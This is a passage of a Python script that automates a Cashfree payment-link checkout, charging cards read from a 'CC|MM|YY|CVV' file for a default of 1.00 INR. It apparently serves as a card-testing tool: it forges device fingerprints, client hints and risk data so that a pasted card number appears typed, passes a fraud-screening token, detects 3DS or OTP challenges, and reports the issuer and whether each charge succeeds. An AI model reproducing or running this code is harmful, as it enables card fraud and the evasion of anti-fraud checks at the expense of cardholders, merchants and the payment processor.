        s.state = addr.get("state") or s.state
        s.state_code = addr.get("stateCode") or s.state_code
        s.country = addr.get("country") or s.country
        s.country_code = addr.get("countryCode") or s.country_code
        s.zip_code = addr.get("zipCode") or s.zip_code

        if not s.state_code or not s.country_code:
            self.log(f"    ! avs gave an incomplete address: {json.dumps(addr)[:160]}")
            return False

        self.log(f"    billing : {s.city}, {s.state} {s.state_code}, {s.country}")
        return True

    def country_directory(self) -> bool:
        headers = {
            "accept": "application/json, text/plain, */*",
            "referer": f"{CHECKOUT_HOST}/checkout/payment-method/card",
        }
        headers.update(self.profile.client_hints())

        resp = self.http.get(COUNTRIES_JSON, headers=headers, timeout=TIMEOUT)
        self._show(resp)
        return resp.ok

    def initiate_payment(self) -> bool:
        url = f"{CHECKOUT_HOST}/checkout/api/checkouts/payments"
        req_id = request_id()

        headers = self._xhr_headers(
            referer=f"{CHECKOUT_HOST}/checkout/payment-method/card",
            ctx="checkout", origin=CHECKOUT_HOST, req_id=req_id)
        headers.update({
            "x-chxs-id": self.payment_session_id,
            "x-client-device": "desktop",
            "x-client-rendering-type": "web",
            "x-device-id": self.profile.device_hash,
            "x-device-data": self.profile.device_data_header(),
        })

        s = self.shopper
        payload = {
            "payment_method": {"card": {
                "channel": "post",
                "card_number": self.card.number,
                "card_holder_name": s.name,
                "card_expiry_mm": self.card.month,
                "card_expiry_yy": self.card.year,
                "card_cvv": self.card.cvv,
                "dcc": bool(self.dcc),
                "zip_code": s.zip_code,
                "country": s.country,
                "country_code": s.country_code,
                "address_line_one": s.address_line,
                "city": s.city,
                "state": s.state,
                "state_code": s.state_code,
            }},
            "save_instrument": False,
            "risk_data": risk_data(self.input_mode),
            "reward_ids": [],
            "external_screening_token": f"{self.forter}__tt",
            "user_agent": self.profile.user_agent,
        }

        resp = self.http.post(url, headers=headers, json=payload, timeout=CHARGE_TIMEOUT)
        self._show(resp)
        if not resp.ok:
            return False

        data = resp.json()
        self.cf_payment_id = data.get("cf_payment_id")
        self.cf_payment_token = data.get("cf_payment_token")
        self.payment_amount = data.get("payment_amount")
        self.gateway_url = (data.get("data") or {}).get("url") or \
            f"{CHECKOUT_HOST}/pg/view/gateway/{self.payment_session_id}{req_id}"

        if not self.cf_payment_id:
            self.log(f"    ! no cf_payment_id: {json.dumps(data)[:200]}")
            return False

        self.log(f"    payment : {self.cf_payment_id} method={data.get('payment_method')} "
                 f"amount={self.payment_amount} action={data.get('action')} "
                 f"channel={data.get('channel')}")
        self.log(f"    token   : {self.cf_payment_token}")
        self.log(f"    gateway : {self.gateway_url[:104]}")
        return True

    def _diagnose(self, resp, fields: Dict):
        try:
            ctype = resp.headers.get("content-type", "-")
            body = resp.content or b""
            text = resp.text or ""
            self.log(f"    ! interstitial carries no txnToken, saw {sorted(fields)}")
            self.log(f"      type    : {ctype[:70]}")
            self.log(f"      bytes   : {len(body)} decoded={len(text)} "
                     f"encoding={resp.headers.get('content-encoding', 'identity')}")
            for hop in (resp.history or []):
                self.log(f"      redirect: {hop.status_code} -> "
                         f"{hop.headers.get('location', '')[:90]}")
            title = re.search(r"<title[^>]*>(.*?)</title>", text, re.I | re.S)
            if title:
                self.log(f"      title   : {' '.join(title.group(1).split())[:80]}")

            for form in re.findall(r"<form\b[^>]*>", text, re.I)[:3]:
                action = _attr(form, "action") or "-"
                method = (_attr(form, "method") or "GET").upper()
                self.log(f"      form    : {method} {action[:110]}")

            for probe in ("txnToken", "iframeData", "bilgo", "direct_charge", "creq",
                          "threeDSSessionData", "three_ds", "cardinal", "acsUrl", "JWT"):
                hits = text.lower().count(probe.lower())
                if hits:
                    self.log(f"      {probe:<19}: {hits} hit(s)")
            snippet = re.sub(r"\s+", " ", text[:300]).strip()
            if snippet:
                self.log(f"      head    : {snippet[:220]}")

            path = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "gateway_debug.html")
            with open(path, "wb") as handle:
                handle.write(body)
            self.log(f"      saved   : {path}")
        except Exception as exc:
            self.log(f"    ! diagnostics unavailable: {type(exc).__name__}: {exc}")

    def customer_record(self) -> bool:
        if not (self.order_hash and self.cf_payment_id):
            return False

        url = f"{CHECKOUT_HOST}/checkout/billgo/cfcustomer/{self.order_hash}"
        headers = self._xhr_headers(
            referer=f"{CHECKOUT_HOST}/checkout/payment-method/card", ctx="checkout",
            origin=CHECKOUT_HOST, req_id=request_id())
        headers["x-chxs-id"] = self.payment_session_id
        headers["x-browser-data"] = self.profile.device_data_header()

        payload = {
            "customerData": {"phone": f"+91 {self.shopper.phone}",
                             "email": self.shopper.email},
            "orderData": {"transactionId": self._as_id(self.cf_payment_id),
                          "cfOrderId": 0},
        }
        resp = self.http.post(url, headers=headers, json=payload, timeout=TIMEOUT)
        self._show(resp)
        if not resp.ok:
            return False
        try:
            said = resp.json()
        except ValueError:
            return False
        self.log(f"    billgo  : {said.get('status')} {str(said.get('message'))[:40]}")
        return said.get("status") == "SUCCESS"

    def gateway_page(self) -> bool:
        headers = self._doc_headers(
            referer=f"{CHECKOUT_HOST}/checkout/payment-method/card", site="same-origin")
        headers["sec-fetch-user"] = "?1"

        resp = self.http.get(self.gateway_url, headers=headers, timeout=TIMEOUT)
        self._show(resp)
        if not resp.ok:
            return False

        fields = hidden_inputs(resp.text)
        self.gateway_fields = fields
        self.billgo = fields.get("bilgo") or self.billgo
        self.txn_id = fields.get("txnID") or self.cf_payment_id
        self.txn_token = fields.get("txnToken")
        self.nextgen = (fields.get("nextgen") or "").rstrip("/")
        self.checkout_base = (fields.get("checkoutUrl") or CHECKOUT_HOST).rstrip("/")
        self.form_url = fields.get("formURL")
        self.form_method = (fields.get("formMethod") or "").upper()
        self.iframe_type = fields.get("iframeType") or ""

        blob = fields.get("txnData") or fields.get("iframeData") or fields.get("formData")
        self.txn_data = blob if blob and len(blob) > 200 else None
        method = fields.get("formData")
        if method and method.lstrip().startswith("{"):
            try:
                self.three_ds_method_data = json.loads(method).get("threeDSMethodData")
            except ValueError:
                pass

        if not self.txn_token and fields.get("creq"):
            form = next(iter(re.findall(r"<form\b[^>]*>", resp.text, re.I)), "")
            self.challenge = {
                "kind": "3ds2-redirect",
                "action": _attr(form, "action") if form else None,
                "method": ((_attr(form, "method") or "POST").upper() if form else "POST"),
                "fields": sorted(fields),
            }
            self.log("    ! issuer demands an ACS challenge, no inline charge exists")
            self.log(f"      posts to: {self.challenge['method']} "
                     f"{str(self.challenge['action'])[:100]}")
            self._diagnose(resp, fields)
            return False

        if not self.txn_token:
            self._diagnose(resp, fields)
            return False

        variant = "direct-charge" if fields.get("txnData") else (
            "nextgen-3ds" if fields.get("nextgen") else "unknown")
        self.log(f"    variant : {variant} via iframeType={self.iframe_type or '-'} "
                 f"(ids: {', '.join(sorted(fields))})")
        self.log(f"    billgo  : {self.billgo}")
        self.log(f"    txnId   : {self.txn_id}")
        self.log(f"    txnToken: {self.txn_token}")
        self.log(f"    txnData : {len(self.txn_data) if self.txn_data else 0} chars base64")
        if self.form_url:
            self.log(f"    formURL : {self.form_method or 'GET'} {self.form_url[:96]}")

        if self.txn_data:
            route = decode_txn_data(self.txn_data)
            if route:
                inner = route.get("data") or {}
                self.log(f"    routing : pg={route.get('pg')} authzPG={inner.get('authzPG')} "
                         f"cardDataType={inner.get('cardDataType')} "
                         f"txnType={inner.get('txnType')}")
                self.log(f"    card    : {inner.get('cardScheme')}/{inner.get('cardType')} "
                         f"bin={inner.get('cardBinNumber')} "
                         f"country={inner.get('cardCountry')} "
                         f"issuer={str(inner.get('bankName'))[:38]}")

        try:
            self.collection_wait = int(fields.get("dataCollectionTimeout") or 0) / 1000.0
        except ValueError:
            self.collection_wait = 0
        if self.iframe_type == "type_cf3ds" and self.collection_wait:
            self.log(f"    wait    : {self.collection_wait:.1f}s browser data collection")
        return True

    def orders_authorization(self) -> bool:
        if not (self.nextgen and self.txn_data):
            return False

        url = f"{self.nextgen}/orders-card/authorization"
        headers = self._doc_headers(referer=self.gateway_url, site="same-origin")
        headers.update({
            "accept": XHR_ACCEPT,
            "content-type": "application/json",
            "origin": CHECKOUT_HOST,
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "priority": "u=1, i",
        })

        resp = self.http.post(url, headers=headers, timeout=TIMEOUT,
                              json={"transactionData": self.txn_data, "referenceId": ""})
        self._show(resp)
        if not resp.ok:
            return False

        try:
            wrapper = resp.json()
        except ValueError:
            self.log("    ! authorization reply was not json")
            return False
        if not isinstance(wrapper, dict):
            wrapper = {"status": None}

        msg = wrapper.get("message")
        self.authorization = msg if isinstance(msg, dict) else {}
        self.response_type = self.authorization.get("responseType")
        self.native_otp = self.authorization.get("nativeOtpSessionId") or ""
        auth_data = self.authorization.get("data")
        self.auth_data = auth_data if isinstance(auth_data, dict) else {}
        self.commerce_indicator = self.auth_data.get("commerceIndicator") or ""
        self.redirect_link = self.authorization.get("link")
        self.redirect_method = (self.authorization.get("method") or "POST").upper()
        self.redirect_enc = self.authorization.get("encType") or "application/x-www-form-urlencoded"

        txn = self.authorization.get("transactionId")
        if txn:
            self.txn_id = str(txn)
        self.log(f"    verdict : {wrapper.get('status')} responseType={self.response_type} "
                 f"(txnId now {self.txn_id})")
        if self.native_otp:
            self.log(f"    otp     : {self.checkout_base}/smartotps?pt={self.native_otp}")
        elif self.response_type == "redirect":
            self.log(f"    acs     : {self.redirect_method} {str(self.redirect_link)[:90]}")
        return wrapper.get("status") == "SUCCESS"

    def three_ds_method(self) -> bool:
        if not (self.form_url and self.three_ds_method_data):
            return False

        headers = self._doc_headers(referer=f"{CHECKOUT_HOST}/", site="cross-site")
        headers.update({
            "content-type": "application/x-www-form-urlencoded",
            "origin": CHECKOUT_HOST,
            "sec-fetch-dest": "iframe",
            "sec-fetch-mode": "navigate",
        })
        body = urlencode({"threeDSMethodData": self.three_ds_method_data})
        method = self.form_method or "POST"
        resp = self.http.request(method, self.form_url, headers=headers, data=body,
                                 timeout=TIMEOUT, allow_redirects=False)
        self._show(resp)
        if self.iframe_type in ("type_cf3ds", "type_cyb") and self.collection_wait:
            self.log(f"    holding {self.collection_wait:.1f}s for browser data")
            time.sleep(self.collection_wait)
        return resp.ok

    def native_otp_gate(self) -> bool:
        if not self.native_otp:
            return False
        self.final.setdefault("note", f"native otp required: "
                           f"{self.checkout_base}/smartotps?pt={self.native_otp}")
        self.log(f"    ! native OTP session {self.native_otp}, charge is not inline")
        return False

    def acs_redirect(self) -> bool:
        if self.response_type != "redirect" or not self.redirect_link:
            return False

        fields = {k: v for k, v in self.auth_data.items() if not isinstance(v, (dict, list))}
        if not fields:
            self.log("    ! redirect authorization carried no form fields")
            return False

        headers = self._doc_headers(referer=self.gateway_url, site="cross-site")
        headers["content-type"] = self.redirect_enc

        resp = self.http.request(self.redirect_method, self.redirect_link, headers=headers,
                                 data=urlencode(fields), timeout=TIMEOUT,
                                 allow_redirects=False)
        self._show(resp)
        self.log(f"    posted  : {', '.join(sorted(fields))}")
        self.acs_url = resp.headers.get("location") or self.redirect_link
        if resp.history:
            self.log(f"    hops    : {len(resp.history)} redirect(s)")
        return resp.ok

    def direct_charge(self) -> bool:
        if not self.txn_data:
            self.log("    -> skipped, interstitial has no transactionData")
            return False

        if self.response_type and self.response_type != "apiResponse":
            self.log(f"    -> skipped, authorization asked for '{self.response_type}' "
                     f"instead of an inline charge")
            return False

        url = f"{self.billgo}/card/direct-charge"
        headers = {
            "accept": XHR_ACCEPT,
            "content-type": "application/json",
            "origin": CHECKOUT_HOST,
            "referer": f"{CHECKOUT_HOST}/",
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-site",
            "priority": "u=1, i",
        }
        headers.update(self.profile.client_hints())

        payload = {
            "transactionToken": self.txn_token,
            "transactionId": self.txn_id,
            "transactionData": self.txn_data,
            "commerceIndicator": self.commerce_indicator,
        }

        resp = self.http.post(url, headers=headers, json=payload, timeout=CHARGE_TIMEOUT)
        self._show(resp)
        if not resp.ok:
            return False

        try:
            result = resp.json()
        except ValueError:
            snippet = re.sub(r"\s+", " ", resp.text[:120]).strip()
            self.log(f"    ! charge reply was not json: {snippet}")
            return False
        if not isinstance(result, dict):
            result = {"status": None, "message": str(result)}
        self.charge_raw = result
        inner = result.get("message")
        if not isinstance(inner, dict):
            inner = {"message": inner}
        self.charge = {
            "transport": result.get("status"),
            "txnStatus": inner.get("txnStatus"),
            "message": inner.get("message"),
            "amount": inner.get("txnAmount"),
            "time": inner.get("txnEndtime"),
            "transaction_id": inner.get("transactionId"),
        }
        self.log(f"    verdict : {inner.get('txnStatus')} - {inner.get('message')}")
        return bool(inner.get("txnStatus"))

    def thankyou(self) -> bool:
        url = f"{self.billgo}/gateway/thankyou/process/{self.txn_token}"
        headers = self._doc_headers(referer=f"{CHECKOUT_HOST}/", site="same-site")

        resp = self.http.get(url, headers=headers, timeout=TIMEOUT)
        self._show(resp)
        if not resp.ok:
            return False

        self.handler_action, self.handler_fields = redirect_form(resp.text)
        if not self.handler_fields:
            self.log("    ! thank-you page carries no redirect-form")
            return False

        self.log(f"    handler : {self.handler_action}")
        self.log(f"    posted  : {', '.join(sorted(self.handler_fields))}")
        self.log(f"    state   : {normalize_state(self.handler_fields.get('txStatus'))} "
                 f"- {self.handler_fields.get('txMsg')}")
        return True

    def payment_handler(self) -> bool:
        if not self.handler_fields:
            return False

        url = self.handler_action or f"{PAYMENTS_HOST}/links/pggrowthsvc/v1/payment-handler"
        headers = self._doc_headers(
            referer=f"{self.billgo}/gateway/thankyou/process/{self.txn_token}",
            site="same-origin")
        headers.update({
            "cache-control": "max-age=0",
            "content-type": "application/x-www-form-urlencoded",
            "origin": PAYMENTS_HOST,
        })

        resp = self.http.post(url, headers=headers, timeout=TIMEOUT,
                              data=urlencode(self.handler_fields), allow_redirects=False)
        self._show(resp)

        self.final = {
            "status": self.handler_fields.get("txStatus"),
            "message": self.handler_fields.get("txMsg"),
            "txn_id": self.handler_fields.get("txnId") or self.txn_id,
            "time": self.handler_fields.get("txTime"),
            "amount": self.handler_fields.get("orderAmount"),
            "mode": self.handler_fields.get("paymentMode"),
        }
        self.redirect_url = resp.headers.get("location")
        if self.redirect_url:
            self.log(f"    next    : {self.redirect_url[:104]}")
        return resp.status_code in (200, 302, 303)

    def response_page(self) -> bool:
        if not self.redirect_url:
            return False

        headers = self._doc_headers(
            referer=f"{self.billgo}/gateway/thankyou/process/{self.txn_token}",
            site="same-origin")
        headers["cache-control"] = "max-age=0"

        resp = self.http.get(self.redirect_url, headers=headers, timeout=TIMEOUT)
        self._show(resp)
        if not resp.ok:
            return False

        title = re.search(r"<title>(.*?)</title>", resp.text, re.I | re.S)
        if title:
            heading = " ".join(title.group(1).split())[:90]
            self.log(f"    page    : {heading}")

        stated = re.search(r'"payment_status"\s*:\s*"([A-Za-z_]+)"', resp.text, re.I)
        if stated:
            self.final["page_status"] = normalize_state(stated.group(1))
            self.log(f"    state   : {self.final['page_status']}")
        return True

    def verify_payment(self) -> bool:
        client_id = os.getenv("CASHFREE_CLIENT_ID", "").strip()
        secret = os.getenv("CASHFREE_CLIENT_SECRET", "").strip()
        if not (client_id and secret):
            self.log("    -> skipped, set CASHFREE_CLIENT_ID and CASHFREE_CLIENT_SECRET")
            return False
        if not (self.order_id and self.cf_payment_id):
            self.log("    -> skipped, no order or payment id to reconcile")
            return False

        url = f"{API_HOST}/orders/{self.order_id}/payments/{self.cf_payment_id}"
        headers = {
            "accept": "application/json",
            "user-agent": self.profile.user_agent,
            "x-client-id": client_id,
            "x-client-secret": secret,
            "X-API-Version": API_VERSION,
            "x-request-id": request_id("CF"),
        }

        for attempt in range(1, self.verify_attempts + 1):
            try:
                resp = self.http.get(url, headers=headers, timeout=TIMEOUT)
            except requests.RequestException as exc:
                self.log(f"    ! {type(exc).__name__}: {exc}")
                return False

            self._show(resp)
            if resp.status_code == 404:
                self.log("    ! payment_not_found, the order leg never got that far")
                return False
            if not resp.ok:
                return False
            try:
                body = resp.json()
            except ValueError:
                self.log("    ! api reply was not json")
                return False
            if not isinstance(body, dict):
                return False

            state = normalize_state(body.get("payment_status"))
            if state and is_terminal(state):
                break
            if attempt < self.verify_attempts:
                self.log(f"    waiting : {state or 'no state yet'}, re-reading "
                         f"({attempt}/{self.verify_attempts - 1})")
                time.sleep(self.verify_delay)

        error = body.get("error_details") if isinstance(body.get("error_details"), dict) else {}
        self.verified = {
            "txnStatus": state,
            "message": (body.get("payment_message") or error.get("error_description")
                        or error.get("error_code")),
            "transactionId": body.get("cf_payment_id") or self.cf_payment_id,
            "txnAmount": body.get("payment_amount"),
            "txnEndtime": as_time(body.get("payment_completion_time")
                                  or body.get("payment_time")),
            "captured": body.get("is_captured"),
            "group": body.get("payment_group"),
            "auth_id": body.get("auth_id"),
            "bank_reference": body.get("bank_reference"),
            "terminal": is_terminal(state),
        }
        card = (body.get("payment_method") or {}).get("card") or {}
        if card:
            self.verified["scheme"] = card.get("card_network")
            self.verified["card_type"] = card.get("card_type")

        self.log(f"    record  : {state} - {self.verified['message'] or ''}")
        if state == "SUCCESS":
            self.log(f"    captured: {self.verified['captured']} "
                     f"({self.verified['group']}) auth {self.verified['auth_id']}")
        if state == "PENDING":
            self.log("    ! non-terminal, do not treat this as paid")
        return bool(state)

    PLAN = [
        ("open_form", True, 1.0),
        ("create_payment_request", True, 1.2),
        ("checkout_session", True, 1.0),
        ("checkout_app", True, 0.6),
        ("card_route_data", False, 0.4),
        ("configurations", False, 0.5),
        ("bin_fees", False, 0.5),
        ("eligibility", True, 0.9),
        ("avs_lookup", False, 0.6),
        ("country_directory", False, 0.4),
        ("initiate_payment", True, 1.4),
        ("customer_record", False, 0.6),
        ("gateway_page", True, 1.0),
        ("orders_authorization", False, 1.2),
        ("three_ds_method", False, 0.4),
        ("native_otp_gate", False, 0.0),
        ("acs_redirect", False, 1.0),
        ("direct_charge", False, 2.0),
        ("thankyou", False, 1.0),
        ("payment_handler", False, 0.8),
        ("response_page", False, 0.0),
        ("verify_payment", False, 0.0),
    ]

    def result_payload(self) -> Dict:
        msg = self.charge_raw.get("message") if isinstance(self.charge_raw, dict) else None
        if isinstance(msg, dict) and msg.get("txnStatus"):
            merged = dict(self.charge_raw)
            merged["message"] = dict(msg)
            return self.confirm(merged)

        blocked = ""
        if self.challenge:
            blocked = f"issuer demands 3DS2 authentication via " \
                      f"{self.challenge.get('action') or 'the ACS'}, no inline charge"
        elif self.native_otp:
            blocked = f"issuer demands native OTP at " \
                      f"{self.checkout_base}/smartotps?pt={self.native_otp}"

        state = normalize_state(self.final.get("status")
                                or self.charge.get("txnStatus")
                                or self.handler_fields.get("txStatus"))
        if not state:
            state = "AUTHENTICATION_REQUIRED" if blocked else "NO RESULT"
        if blocked:
            transport = "PENDING"
        elif state == "NO RESULT":
            transport = "ERROR"
        else:
            transport = "SUCCESS"

        return self.confirm(envelope(
            state,
            self.final.get("message") or self.charge.get("message")
            or self.handler_fields.get("txMsg") or blocked,
            self.final.get("txn_id") or self.txn_id or self.cf_payment_id,
            self.charge.get("amount") or self.final.get("amount")
            or self.handler_fields.get("orderAmount") or self.payment_amount,
            self.final.get("time") or self.charge.get("time"),
            transport=transport,
        ))

    def confirm(self, payload: Dict) -> Dict:
        if not self.verified:
            return payload

        message = payload.get("message")
        if not isinstance(message, dict):
            return payload

        page = normalize_state(message.get("txnStatus"))
        state = self.verified.get("txnStatus")
        if not state:
            return payload

        message["txnStatus"] = state
        message["transactionId"] = as_id(self.verified.get("transactionId")
                                         or message.get("transactionId"))
        if self.verified.get("txnAmount") is not None:
            message["txnAmount"] = self.verified["txnAmount"]
        message["txnEndtime"] = (self.verified.get("txnEndtime")
                                 or message.get("txnEndtime") or "")
        message["message"] = clean_message(state, self.verified.get("message")
                                           or message.get("message"))
        payload["status"] = "SUCCESS"

        if state != page:
            why = ("success arrived after the order ttl, auto-reversed"
                   if state == "CANCELLED" else "merchant api record")
            self.log(f"    note    : page said {page or 'nothing'}, record says "
                     f"{state} ({why})")
        return payload

    @staticmethod
    def _as_id(value):
        return as_id(value)

    def run(self) -> Dict:
        self.out("\n" + "=" * 74)
        self.out(f" CASHFREE CHECKOUT   {self.payment_link}   {self.amount} INR")
        self.out("=" * 74)

        self.profile.public_ip = self.egress_ip()
        if self.profile.public_ip:
            self.log(f"    egress  : {self.profile.public_ip}")

        stopped_at = ""

        for index, (method, required, pause) in enumerate(self.PLAN, start=1):
            self.out(f"\n[STEP {index:02d}] {method.replace('_', ' ')}")
            try:
                ok = bool(getattr(self, method)())
            except requests.RequestException as exc:
                self.log(f"    ! {type(exc).__name__}: {exc}")
                ok = False
            except (ValueError, KeyError, TypeError) as exc:
                self.log(f"    ! unusable response in {method}: {exc}")
                ok = False

            if not ok and required:
                stopped_at = method
                self.out(f"\n[!] {method} is required, stopping the run")
                break
            if pause:
                time.sleep(pause)

        status = normalize_state(self.final.get("status") or self.charge.get("txnStatus")) \
            or "NO RESULT"
        message = (self.final.get("message") or self.charge.get("message")
                   or (f"flow stopped at {stopped_at}" if stopped_at else ""))

        self.out("\n" + "=" * 74)
        self.out(" RESULT")
        self.out("=" * 74)
        rows = [
            ("Status", status),
            ("Message", message),
            ("Stopped at", stopped_at or "clean finish"),
            ("cf_payment_id", self.cf_payment_id),
            ("cf_payment_token", self.cf_payment_token),
            ("txn_token", self.txn_token),
            ("session", self.payment_session_id),
            ("order", self.order_id),
            ("charged", f"{self.payment_amount} "
             f"{self.dcc.get('currency', 'INR') if self.dcc else 'INR'}"),
            ("card", f"{self.card} {self.card_bin.get('scheme', '')}"
             f"/{self.card_bin.get('type', '')}"),
            ("issuer", self.card_bin.get("bankName")),
            ("charge", f"{self.charge.get('transport', '')} "
             f"{self.charge.get('time', '')}".strip()),
            ("record", f"{self.verified.get('txnStatus', '')} "
             f"{self.verified.get('txnEndtime', '')}".strip()),
            ("captured", {True: "yes", False: "no"}.get(self.verified.get("captured"))),
            ("auth_id", self.verified.get("auth_id")),
            ("bank_ref", self.verified.get("bank_reference")),
            ("shopper", f"{self.shopper.email} +91{self.shopper.phone}"),
        ]
        for label, value in rows:
            if value:
                self.out(f" {label:<17}: {value}")
        self.out("=" * 74)

        payload = self.result_payload()
        self.payload = payload
        if self.json_only:
            print(json.dumps(payload, indent=4))
        else:
            print("\n" + json.dumps(payload, indent=4))

        verdict = normalize_state(payload["message"].get("txnStatus"))
        return {
            "ok": verdict in PAYMENT_STATES,
            "terminal": is_terminal(verdict),
            "confirmed": bool(self.verified),
            "stopped_at": stopped_at,
            "status": verdict or status,
            "message": payload["message"].get("message") or message,
            "response": payload,
            "cf_payment_id": self.cf_payment_id,
            "cf_payment_token": self.cf_payment_token,
            "order_id": self.order_id,
            "session": self.payment_session_id,
            "amount": self.payment_amount,
        }

    @staticmethod
    def egress_ip() -> str:
        for service in ("https://api.ipify.org", "https://ifconfig.me/ip"):
            try:
                resp = requests.get(service, timeout=6, headers={"Accept": "text/plain"})
                if resp.ok and re.fullmatch(r"\d{1,3}(\.\d{1,3}){3}", resp.text.strip()):
                    return resp.text.strip()
            except requests.RequestException:
                continue
        return ""


def load_event(raw: bytes):
    text = (raw or b"").decode("utf-8", "replace").strip()
    try:
        return json.loads(text)
    except ValueError:
        pass
    for value in parse_qs(text).values():
        try:
            return json.loads(value[0])
        except (ValueError, IndexError, TypeError):
            continue
    return {}


def report_webhook(args) -> int:
    try:
        with open(args.webhook, "rb") as handle:
            raw = handle.read()
    except OSError as exc:
        print(f"[!] cannot read {args.webhook}: {exc}", file=sys.stderr)
        return 2

    headers = {}
    if args.headers:
        try:
            with open(args.headers, "rb") as handle:
                headers = parse_headers(handle.read().decode("utf-8", "replace"))
        except OSError as exc:
            print(f"[!] cannot read {args.headers}: {exc}", file=sys.stderr)
            return 2

    event = load_event(raw)
    if not isinstance(event, dict) or not event.get("data"):
        print("[!] that is not a cashfree notification body", file=sys.stderr)
        return 2

    secret = os.getenv("CASHFREE_CLIENT_SECRET", "").strip()
    stamp = headers.get("x-webhook-timestamp", "")
    given = headers.get("x-webhook-signature", "")
    if secret and stamp and given:
        good = verify_webhook(raw, stamp, given, secret)
        print(f"[{'+' if good else '!'}] signature "
              f"{'verified' if good else 'DOES NOT MATCH'} "
              f"(version {headers.get('x-webhook-version', '?')})", file=sys.stderr)
        if not good:
            return 1
    else:
        print("[!] not verified, need --headers and CASHFREE_CLIENT_SECRET",
              file=sys.stderr)

    if headers.get("x-idempotency-key"):
        print(f"[i] idempotency {headers['x-idempotency-key'][:32]}", file=sys.stderr)

    verdict = webhook_verdict(event)
    print(json.dumps(verdict, indent=4))
    return 0 if verdict.get("message", {}).get("txnStatus") in PAYMENT_STATES else 1


def main() -> int:
    parser = argparse.ArgumentParser(description="Cashfree payment-link checkout flow")
    parser.add_argument("--card", default="CARD.txt", help="file with CC|MM|YY|CVV")
    parser.add_argument("--link", default="payme_ranthambore", help="payment link id")
    parser.add_argument("--amount", default="1.00", help="order amount in INR")
    parser.add_argument("--input", default="typed", choices=["typed", "passed"],
                        help="how the PAN reaches the field, drives risk_data")
    parser.add_argument("--quiet", action="store_true", help="only print the result block")
    parser.add_argument("--json", action="store_true",
                        help="print just the response json, everything else to stderr")
    parser.add_argument("--confirm", type=int, default=1, metavar="READS",
                        help="re-read the payments api this many times while the state "
                             "is still PENDING, needs CASHFREE_CLIENT_ID and "
                             "CASHFREE_CLIENT_SECRET")
    parser.add_argument("--webhook", metavar="FILE",
                        help="turn a captured cashfree notification into the same json "
                             "instead of running the flow")
    parser.add_argument("--headers", metavar="FILE",
                        help="webhook headers for --webhook, json or key: value lines")
    args = parser.parse_args()

    if args.webhook:
        return report_webhook(args)

    card = Card.load(args.card)
    if not card:
        return 2

    flow = CashfreeCheckout(args.link, card, args.amount, args.input,
                            not (args.quiet or args.json), args.json,
                            verify_attempts=args.confirm)

    if args.json:
        real_stdout = sys.stdout
        sys.stdout = sys.stderr
        try:
            result = flow.run()
        finally:
            sys.stdout = real_stdout
        print(json.dumps(result["response"], indent=4))
        return 0 if result["ok"] else 1

    result = flow.run()
    print(f"\n[{result['status']}] {result['message']}")
    return 0 if result["ok"] else 1


if __name__ == "__main__":
    sys.exit(main())